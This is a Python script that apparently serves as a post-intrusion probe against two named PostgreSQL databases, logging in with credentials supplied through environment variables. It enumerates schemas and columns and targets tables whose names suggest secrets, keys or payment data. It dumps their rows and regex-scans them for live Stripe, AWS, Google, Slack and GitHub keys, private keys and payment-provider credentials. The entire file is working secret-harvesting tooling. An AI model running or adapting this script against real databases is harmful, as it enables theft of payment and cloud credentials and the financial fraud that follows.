import os, sys, time, re, json
import psycopg2
from base64 import b64decode

DBS = [
 ("DVLA_RDS", os.environ["PG1_HOST"], int(os.environ.get("PG1_PORT","5432")), os.environ["PG1_DB"], os.environ["PG1_USER"], b64decode(os.environ["PG1_PASS_B64"]).decode()),
 ("QUEEVR_DO", os.environ["PG2_HOST"], int(os.environ.get("PG2_PORT","25060")), os.environ["PG2_DB"], os.environ["PG2_USER"], b64decode(os.environ["PG2_PASS_B64"]).decode()),
]
WIDE = re.compile(r'sk_live_[A-Za-z0-9]{6,}|sk_test_[A-Za-z0-9]{6,}|paystack|stripe|hubtel|tazapay|flutterwave|razorpay|paypal|AWS_SECRET|PARTNER_KEY|HASHKEY|AKIA[0-9A-Z]{16}|AIzaSy[A-Za-z0-9_-]{30,}|AQ\.Ab8R|xox[bp]-|-----BEGIN|ghp_[A-Za-z0-9]{30,}', re.I)
COLHIT = re.compile(r'secret|token|key|passw|pwd|credential|api|payment|pay|provider|integration|merchant|public|private|auth|config|setting|option|env', re.I)
EXCL = ('pg_catalog','information_schema','pg_toast')

def trunc(v, n=1500):
    s = str(v)
    return s if len(s) <= n else s[:n] + '...<TRUNC>'

def run(name, host, port, db, user, pwd):
    print("="*100)
    print("### %s %s:%s db=%s user=%s" % (name, host, port, db, user))
    conn = None
    for attempt in range(1, 3):
        try:
            t = time.time()
            conn = psycopg2.connect(host=host, port=port, dbname=db, user=user, password=pwd,
                                    connect_timeout=25, sslmode="require", application_name="probe15581")
            print("AUTH_OK %s attempt=%d elapsed=%.2f" % (name, attempt, time.time()-t))
            break
        except Exception as e:
            print("AUTH_ERR %s attempt=%d %s: %s" % (name, attempt, type(e).__name__, str(e)[:400]))
            time.sleep(4)
    if conn is None:
        print("### %s UNREACHABLE/AUTHFAIL" % name); return
    try:
        cur = conn.cursor()
        def q(sql, tag=""):
            try:
                cur.execute(sql)
                rows = cur.fetchall()
                print("---- %s rows=%d" % (tag or sql[:80], len(rows)))
                for r in rows:
                    print("\t".join("NULL" if v is None else trunc(v) for v in r))
                return rows
            except Exception as e:
                print("---- ERR %s :: %s: %s" % (tag or sql[:60], type(e).__name__, str(e)[:300]))
                conn.rollback()
                return []
        cur.execute("SET default_transaction_read_only=on")
        cur.execute("SET statement_timeout='60s'")
        q("select version()", "version")
        q("select current_user, inet_server_addr()::text, current_database(), (select setting from pg_settings where name='data_directory')", "identity")
        q("select nspname from pg_namespace where nspname not in ('pg_catalog','information_schema','pg_toast') and nspname not like 'pg_%' order by 1", "schemas")
        q("select schemaname, relname, n_live_tup, pg_size_pretty(pg_total_relation_size(relid)) from pg_stat_user_tables order by n_live_tup desc limit 300", "tables_by_rows")
        # candidate columns
        cols = q("""select table_schema, table_name, column_name, data_type from information_schema.columns
                 where table_schema not in ('pg_catalog','information_schema','pg_toast')
                 order by 1,2,ordinal_position""", "all_columns")
        # candidate tables: name looks like config/settings/env OR has sensitive column
        target_tables = {}
        for sch, tbl, col, dt in cols:
            if COLHIT.search(tbl) or COLHIT.search(col):
                target_tables.setdefault((sch, tbl), set()).add(col)
        print("#### CANDIDATE TABLES: %d" % len(target_tables))
        for (sch, tbl) in list(target_tables)[:200]:
            print("CANDIDATE %s.%s cols=%s" % (sch, tbl, ",".join(sorted(target_tables[(sch,tbl)])[:25])))
        # dump candidate tables (limited) and scan for WIDE
        hits = []
        buf = []
        for idx, (sch, tbl) in enumerate(list(target_tables.items())[:200]):
            sql = 'select * from "%s"."%s" limit 300' % (sch.replace('"','""'), tbl.replace('"','""'))
            try:
                cur.execute(sql)
                names = [d[0] for d in cur.description]
                rows = cur.fetchall()
            except Exception as e:
                print("DUMP_ERR %s.%s %s" % (sch, tbl, str(e)[:200])); conn.rollback(); continue
            print("==== DUMP %s.%s rows=%d cols=%s" % (sch, tbl, len(rows), ",".join(names)[:400]))
            for r in rows[:300]:
                line = " | ".join("%s=%s" % (names[i], trunc(v)) for i, v in enumerate(r))
                buf.append("%s.%s :: %s" % (sch, tbl, line))
                m = WIDE.search(line)
                if m:
                    hits.append("%s.%s [%s] %s" % (sch, tbl, m.group(0), line[:1200]))
            if len("\n".join(buf)) > 300000:
                print("\n".join(buf)); buf = []
        if buf: print("\n".join(buf))
        print("#### WIDE HITS: %d" % len(hits))
        for h in sorted(set(hits))[:200]:
            print("HIT " + h)
        # recent write smoke test
        q("""select schemaname, relname, n_tup_ins, n_tup_upd, n_live_tup from pg_stat_user_tables
             where n_live_tup > 0 order by (n_tup_ins+n_tup_upd) desc limit 20""", "write_activity")
    finally:
        try: conn.close()
        except Exception: pass

for a in DBS:
    try: run(*a)
    except Exception as e:
        print("FATAL %s %s: %s" % (a[0], type(e).__name__, str(e)[:300]))
print("== DONE ==")
